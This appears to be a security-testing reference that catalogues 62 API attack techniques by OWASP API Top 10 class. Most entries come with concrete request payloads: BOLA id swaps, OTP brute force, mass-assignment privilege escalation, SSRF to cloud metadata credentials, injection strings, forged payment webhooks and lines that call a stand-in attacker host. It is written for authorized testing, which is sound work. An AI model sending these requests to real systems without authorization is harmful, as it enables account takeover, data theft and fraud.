# API Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
request and when to use it. Grouped by OWASP API Top-10 class (§API1…§API10). This is
the API-specific framing — where a technique is really the general bug delivered over
an API, it points to the dedicated skill rather than duplicating it. Replace
destructive actions with read-only PoCs and use your own test accounts/tenants.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §API1 8 · §API2 7 · §API3 7 · §API4 6 · §API5 7 · §API6 5 ·
> §API7 5 · §API8 8 · §API9 5 · §API10 4 = **62** distinct techniques. Pick by the
> inventory row you're on (`02`); authz trinity workflow in `04`.

---

## §API1 — Broken Object Level Authorization (BOLA)

Same root as `../idor`; the API angle is that ids are everywhere and often harvestable.

**▸ 1.1 Path-id swap ★.** Replace the object id with another account's; use account B's
token against account A's object.
```
GET /api/users/‹A-id›/profile      Authorization: Bearer ‹B-token›   → 200 = BOLA
```

**▸ 1.2 Sequential-id enumeration.** Numeric/short ids → walk the space to size the
breach (then stop — don't exfiltrate real data).
```
GET /api/invoices/1001 → /1002 → /1003 ...   (Intruder/Turbo Intruder number payload)
```

**▸ 1.3 Id-in-body / id-in-query.** The id isn't always in the path.
```
POST /api/cart/transfer {"fromAccount":"‹A-id›","toAccount":"‹me›"}
GET  /api/export?userId=‹A-id›
```

**▸ 1.4 Nested / sub-resource id.** Authz checked on the parent but not the child.
```
GET /api/orders/‹my-order›/items/‹other-item-id›
GET /api/users/me/documents/‹other-doc-id›     ← "me" lulls the check, child id isn't scoped
```

**▸ 1.5 UUID/GUID harvest-then-swap.** "Unguessable" ids leak in list endpoints, search,
exports, emails, `Location` headers, or sibling objects — collect, then swap.
```
GET /api/search?q=a   → returns other users' object UUIDs → feed them to /api/obj/{uuid}
```

**▸ 1.6 Wildcard / "me" alias bypass.** Try `me`, `self`, `0`, `current`, `*`, `all`,
negative ids, or omit the id — some handlers fall back to "return everything."
```
GET /api/users/me     vs   GET /api/users/all   vs   GET /api/users/0
```

**▸ 1.7 Multi-tenant id confusion ★.** Keep your token/tenant but target another tenant's
object; try `X-Tenant-Id`, `org_id`, `account_id` swaps independent of the object id.
```
GET /api/orgs/‹other-org›/members      X-Tenant-Id: ‹other-org›
```

**▸ 1.8 HTTP-parameter-pollution id.** Send the id twice (yours + victim's); the authz
layer reads one, the data layer reads the other.
```
GET /api/users?id=‹me›&id=‹victim›        POST body: id=‹me›&id=‹victim›
```

---

## §API2 — Broken Authentication

Login/reset/OTP logic → `../auth`; JWT → `../jwt`; OAuth/SSO → `../oauth-saml`.

**▸ 2.1 No rate limit on login / OTP / reset ★.** Brute credentials or 4–6 digit OTP.
```
POST /api/login {"user":"victim","pass":"§candidate§"}       (Turbo Intruder, no throttle)
POST /api/verify-otp {"phone":"victim","otp":"§0000-9999§"}   (10k tries = full space)
```
⚑ Check per-IP, per-account, *and* per-token limits separately; rotate IP (`X-Forwarded-For`)
only if the program permits. See also §API4.

**▸ 2.2 API key in URL / referer / logs.** Keys in query strings leak via history,
proxies, `Referer`, and analytics.
```
GET /api/data?api_key=‹key›            ← now in every log and the Referer of outbound links
```
Harvest keys from JS, mobile binaries, GitHub, and error messages; then replay.

**▸ 2.3 JWT attacks.** `alg:none`, unsigned acceptance, weak HMAC secret, `kid`
path-traversal/SQLi, `jku`/`x5u` spoofing, claim tampering (`sub`, `role`, `tenant`).
```
{"alg":"none"}  ·  HS256 with guessed secret  ·  swap RS256→HS256 using public key as secret
```
Full workflow + `jwt_tool`/`hashcat` → **`../jwt`**.

**▸ 2.4 OAuth / SSO token abuse.** `redirect_uri` manipulation, stolen `code`, implicit
token leak, audience/issuer confusion, `access_token` from one client used on another.
→ **`../oauth-saml`**.

**▸ 2.5 Token leakage & replay.** No expiry/rotation; reuse an old/refresh token; replay a
one-time link/token; token valid after logout/password change.
```
# log out, then replay the captured Bearer — still 200? broken invalidation
```

**▸ 2.6 Unauthenticated "internal" endpoint.** An endpoint that assumes it's unreachable
and skips auth entirely (health, debug, internal service-to-service, GraphQL).
```
GET /api/internal/users         (no Authorization header)  → 200
```

**▸ 2.7 Weak/basic auth & credential-in-body confusion.** Basic-auth over an endpoint that
also accepts a token; sending creds as JSON vs form changes the code path; default/weak
service creds on management APIs.
```
Authorization: Basic ‹base64(admin:admin)›        (try default service creds)
```

---

## §API3 — Broken Object Property Level Authorization (BOPLA)

Read side = excessive data exposure; write side = mass assignment. Deep-dive in `04`.

**▸ 3.1 Excessive data exposure (read) ★.** The JSON returns fields the UI hides —
`jq` every response for secrets.
```
GET /api/users/me   →  {..., "passwordHash":"...", "role":"admin", "mfaSecret":"...", "internalNotes":"..."}
```

**▸ 3.2 Mass assignment — privilege fields (write) ★.** Add properties the form never
sends; the handler binds the whole body to the model.
```
PATCH /api/users/me {"role":"admin","isAdmin":true,"emailVerified":true,"accountType":"premium"}
POST  /api/users    {"email":"x@y.z","password":"p","role":"superadmin"}
```

**▸ 3.3 Mass assignment — value/ownership fields.** Overwrite price, balance, status,
`user_id`/`owner_id` to reassign or revalue an object.
```
POST /api/orders {"itemId":9,"quantity":1,"price":0.01}
PATCH /api/wallet/me {"balance":1000000}
PATCH /api/posts/42 {"author_id":"‹victim›"}
```

**▸ 3.4 Nested-object mass assignment.** Inject restricted fields inside a nested object
the model deserializes recursively.
```
PATCH /api/users/me {"profile":{"displayName":"x"},"account":{"role":"admin","verified":true}}
```

**▸ 3.5 Parameter-mined hidden property.** Use Arjun/Param Miner (`02`) to discover the
accepted-but-undocumented property name, then set it.
```
# Param Miner finds "approved" is accepted → 
PATCH /api/kyc/me {"approved":true}
```

**▸ 3.6 Response-shape manipulation (over-fetch).** `?fields=`, `?expand=`, `?include=`,
GraphQL-style selection that returns more than intended.
```
GET /api/users/me?fields=*                 GET /api/orders/1?expand=user.paymentMethods
```

**▸ 3.7 Type/representation confusion on write.** Submit the field as an array/object
where a scalar is expected, or send it under a different content-type, to slip past a
property allowlist that only inspects one shape.
```
{"role":["admin"]}      role=admin (as form field, when JSON allowlist is enforced)
```

---

## §API4 — Unrestricted Resource Consumption

**▸ 4.1 Unbounded pagination / page size ★.** Dump everything in one request; breaks DoS
assumptions and amplifies BOLA.
```
GET /api/users?limit=1000000        GET /api/items?page[size]=99999999      ?per_page=0 / all / -1
```

**▸ 4.2 Deep field expansion / nesting.** Force expensive joins or recursion.
```
GET /api/users/1?expand=orders.items.product.reviews.author.orders   (recursive blow-up)
```

**▸ 4.3 Batch/bulk array amplification.** Endpoints taking an array process N items for
one request — send a huge N.
```
POST /api/users/lookup {"ids":[1,2,...,100000]}
POST /api/batch [{...}, {...}, ...×10000]        (also GraphQL batching → ../graphql)
```

**▸ 4.4 Cost-amplification endpoints ★.** Each call bills money / sends SMS-email-push.
```
POST /api/invite {"emails":["a@x","b@x",...×1000]}       POST /api/sms/send (loop → $$$)
```
⚑ These are financial-DoS; demonstrate the *lack of a cap* with a small burst, don't
actually spam. See `08` for safe-PoC rules.

**▸ 4.5 No rate limit → brute/scrape.** Any enumerable/guessable resource with no throttle
(usernames, promo codes, object ids). Overlaps §API1 and §API2.
```
GET /api/username-available?u=§wordlist§       (enumerate the whole userbase)
```

**▸ 4.6 Expensive filter / regex / sort.** ReDoS-prone `?q=` regex, sort on an unindexed
field, or `$where`/`$regex` in a NoSQL filter (→ `../nosqli`).
```
GET /api/search?q=(a+)+$&regex=true            GET /api/items?sort=random&limit=100000
```

---

## §API5 — Broken Function Level Authorization (BFLA)

Role/function enforcement; shares roots with `../access-control`.

**▸ 5.1 Admin endpoint as low-priv user ★.** Call the admin function with a normal token.
```
GET  /api/admin/users           Authorization: Bearer ‹normal-user›   → 200 = BFLA
POST /api/admin/config          {"maintenance":false}
```

**▸ 5.2 HTTP method flip ★.** The UI only sends `GET`/`POST`; the handler also honors
destructive/privileged verbs with weaker (or no) authz.
```
GET /api/posts/42  (allowed)  →  DELETE /api/posts/42   ·   PUT /api/users/42   ·   PATCH /api/orders/42
```

**▸ 5.3 Method-override header.** Smuggle the real verb when the gateway only guards some
methods.
```
POST /api/users/42   X-HTTP-Method-Override: DELETE
POST /api/users/42?_method=PUT
```

**▸ 5.4 Privileged-action function on your own object, then on others.** Role-change,
approve, refund, impersonate functions reachable by non-admins.
```
POST /api/users/me/promote {"role":"admin"}     POST /api/users/‹victim›/promote
POST /api/orders/42/refund                       POST /api/sessions/impersonate {"userId":"‹victim›"}
```

**▸ 5.5 Guess undocumented privileged routes.** `/admin`, `/manage`, `/internal`, `/ops`,
`/v1/admin`, `/api/private/*` (brute with `02` wordlists).
```
POST /api/internal/users/‹victim›/reset-password
```

**▸ 5.6 Role/flag in request controls function path.** A client-sent role/scope header or
field selects a privileged branch the server trusts.
```
GET /api/data   X-Role: admin            GET /api/data?admin=true          {"scope":"admin"}
```

**▸ 5.7 Static-id / predictable admin object.** Admin/system objects at fixed ids (user 1,
org 1, role 0) reachable by function endpoints meant for self-service.
```
PUT /api/roles/1 {"permissions":["*"]}          GET /api/users/1   (the seeded superadmin)
```

---

## §API6 — Unrestricted Access to Sensitive Business Flows

The flow is correct per-request; the harm is automation at scale. Logic →
`../business-logic`; concurrency → `../race-conditions`.

**▸ 6.1 Coupon / promo / referral farming ★.** Redeem repeatedly, or self-refer across
many accounts, past the intended per-user cap.
```
POST /api/coupons/redeem {"code":"WELCOME10"}      (replay N times / N accounts → stacked discount)
POST /api/referral {"ref":"‹my-code›"}             (farm signup bonuses)
```

**▸ 6.2 Limited-inventory / scalping automation.** Script purchase/booking/reservation
faster than humans to corner stock or deny others.
```
POST /api/tickets/reserve {"eventId":9,"qty":4}    (loop; also hold-without-pay to deny)
```

**▸ 6.3 Anti-automation control bypass.** Defeat/skip CAPTCHA, device fingerprint, or
per-account throttles — reuse one solved token, drop the header, or rotate accounts.
```
POST /api/signup {...}            (omit x-captcha-token, or reuse one solved value)
```

**▸ 6.4 Multi-account / Sybil abuse.** Create many accounts via the API to multiply a
per-account benefit (free tier, bonus, vote, review).
```
POST /api/register  ×N          (then each claims the one-per-user reward)
```

**▸ 6.5 Concurrent flow abuse (race) ★.** Fire the sensitive action in parallel to
overrun a "once only" limit — single-use coupon used N times, balance double-spend.
```
# 50 parallel POST /api/coupons/redeem of a single-use code (Turbo Intruder / h2 single-packet)
```
Full technique → **`../race-conditions`**.

---

## §API7 — Server-Side Request Forgery

API delivery of SSRF; full exploitation (metadata, protocols, rebinding) → `../ssrf`.

**▸ 7.1 URL/import param SSRF ★.** The API fetches a URL you supply.
```
POST /api/import {"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
POST /api/fetch  {"source":"http://localhost:8080/admin"}
```

**▸ 7.2 Webhook / callback registration ★.** Register a callback URL pointing inward;
the server calls it server-side.
```
POST /api/webhooks {"callbackUrl":"http://169.254.169.254/latest/meta-data/"}
POST /api/integrations {"endpoint":"http://internal-svc:6379/"}
```

**▸ 7.3 Media/document render SSRF.** Image/PDF/HTML/SVG processors that fetch remote
resources (also XXE via SVG/XML → `../xxe`).
```
POST /api/pdf {"html":"<img src='http://169.254.169.254/latest/meta-data/'>"}
POST /api/avatar {"imageUrl":"http://internal/"}
```

**▸ 7.4 Indirect SSRF via `expand`/`include`/metadata URL.** A field that dereferences a
URL (OpenID discovery, SSO metadata, `jku`, "fetch schema from").
```
POST /api/sso {"metadataUrl":"http://attacker/"}     ?include=https://internal/...
```

**▸ 7.5 Upstream base-URL override.** A param/header that redirects the API's own outbound
calls to a host you choose (chains into API10).
```
X-Upstream-Url: http://attacker/        {"apiBase":"http://internal-svc/"}
```

---

## §API8 — Security Misconfiguration

**▸ 8.1 CORS reflection ★.** `Access-Control-Allow-Origin` reflects arbitrary `Origin`
with `Allow-Credentials: true` → any site reads the authed JSON. → **`../cors`**.
```
GET /api/users/me     Origin: https://attacker.test
→ Access-Control-Allow-Origin: https://attacker.test  +  Access-Control-Allow-Credentials: true
```

**▸ 8.2 Verbose errors / stack traces ★.** Trigger a 500 (bad type, missing field,
oversized value) to leak versions, file paths, SQL, internal hostnames.
```
POST /api/users {"age":"not-a-number"}   →  stack trace with framework + query + path
```

**▸ 8.3 Debug / actuator / management endpoints.** Spring Boot `/actuator/*`, `/env`,
`/heapdump`, `/metrics`, Django debug, `/__debug__`, GraphQL playground in prod.
```
GET /actuator/env        GET /actuator/heapdump   (→ secrets/tokens)   GET /metrics
```

**▸ 8.4 HTTP method tampering ★.** Unexpected verbs route to unguarded handlers, or a
WAF/authz rule only matches `GET`/`POST`.
```
PATCH /api/users/42      TRACE /api/...        DEBUG /api/...       Allow: probe via OPTIONS
```

**▸ 8.5 Content-type confusion ★.** Switch `application/json` → `application/xml` (→ XXE,
`../xxe`), `x-www-form-urlencoded`, or `text/plain` to hit a different parser or dodge a
JSON-only allowlist/CSRF check.
```
POST /api/users  Content-Type: application/xml   <user><role>admin</role></user>
```

**▸ 8.6 Missing security headers / cacheable secrets.** No `X-Content-Type-Options:
nosniff`, sensitive JSON served `Cache-Control: public` (cache/proxy leak → `../web-cache`),
missing `nosniff` on user-controlled content → stored XSS on an API host.
```
GET /api/users/me   →  Cache-Control: public, max-age=3600   (PII cached in shared proxy)
```

**▸ 8.7 Host-header / proxy-header trust.** `Host`, `X-Forwarded-Host`, `X-Forwarded-For`
trusted for routing, link generation, or access decisions. → **`../host-header-attacks`**.
```
POST /api/reset   Host: attacker.test     →  reset link points to attacker's host
GET  /api/admin   X-Forwarded-For: 127.0.0.1   (IP allowlist bypass)
```

**▸ 8.8 Injection delivered through JSON bodies.** SQLi/NoSQLi/command/SSTI/LDAP in a
field — the bug is the sink, the API part is the delivery (nesting, operators, type).
```
{"username":{"$ne":null}}        (NoSQLi → ../nosqli)
{"q":"'; SELECT ... --"}         (SQLi → ../sqli)       {"name":"{{7*7}}"}  (SSTI → ../ssti)
```

---

## §API9 — Improper Inventory Management

**▸ 9.1 Version downgrade ★.** Replay a v2-guarded request against v1/v0/beta/legacy;
old handlers lack the newer authz/validation.
```
GET /api/v2/users/‹victim›  → 403       GET /api/v1/users/‹victim›  → 200
```

**▸ 9.2 Version-header downgrade.** Lower the version pinned in a header, not the path.
```
Accept: application/vnd.‹target›.v1+json        X-API-Version: 2018-01-01
```

**▸ 9.3 Non-prod / internal host pivot ★.** Same API on `dev-/staging-/internal-` host
with debug on, weaker auth, and real data.
```
GET https://staging-api.‹target›/api/users/‹victim›     (auth off in staging)
```

**▸ 9.4 Zombie endpoint from historical client.** Hit a path removed from the current app
but still live server-side (found via Wayback/old JS/old APK).
```
POST /api/v1/legacy/transfer   (deleted from UI years ago, still processes)
```

**▸ 9.5 Shadow/undocumented endpoint.** Endpoints absent from the spec (`/internal/*`,
feature-flagged, debug) that skip the standard auth path.
```
GET /api/internal/export-all      GET /api/__debug/users
```

---

## §API10 — Unsafe Consumption of APIs

The target trusts the APIs *it* calls more than user input.

**▸ 10.1 Poison an upstream response you control ★.** Where the target imports/consumes a
third-party or user-specified service, serve malicious data back (oversized, injection
payloads, unexpected types) and watch it land in a sink unvalidated.
```
# target does: GET https://‹attacker-controlled-service›/profile  →  injects .name into DB/HTML
host a service returning {"name":"<svg onload=...>","role":"admin"}
```

**▸ 10.2 Upstream redirect → SSRF/lateral ★.** The target blindly follows redirects
returned by an upstream API into internal space.
```
attacker upstream responds 302 Location: http://169.254.169.254/...   (target follows it)
```

**▸ 10.3 Trust of upstream-signed / `Location` / id data.** Target accepts an upstream's
claimed identity, price, or status without re-validation (webhook "payment succeeded",
OAuth userinfo `email_verified`, shipping cost).
```
POST /webhook/payment {"status":"paid","amount":0}   (forge the "provider" callback the target trusts)
```

**▸ 10.4 Plaintext/MITM-able upstream channel.** The target calls an upstream over HTTP or
with no cert validation → an on-path attacker (or DNS control) rewrites the response.
Report the *trust* gap even where you can't MITM in-scope.

---

## Choosing fast

- Row takes an **object id**? → §API1 (`04` §BOLA, `../idor`).
- Row is **privileged / verb-flippable / undocumented**? → §API5 + §API9.
- Response **richer than the UI**, or body **accepts extra fields**? → §API3 (`04`).
- Auth/token/OTP in play? → §API2 (`05`, `../jwt`, `../oauth-saml`, `../auth`).
- A **limit/flow/cost** question? → §API4 / §API6 (`06`, `../business-logic`, `../race-conditions`).
- A **URL/webhook/upstream/CORS/error/method**? → §API7/§API8/§API10 (`07`, `../ssrf`, `../cors`).
- A field looks like an injection sink? → §API8.8 + `../sqli` `../nosqli` `../ssti` `../command-injection`.
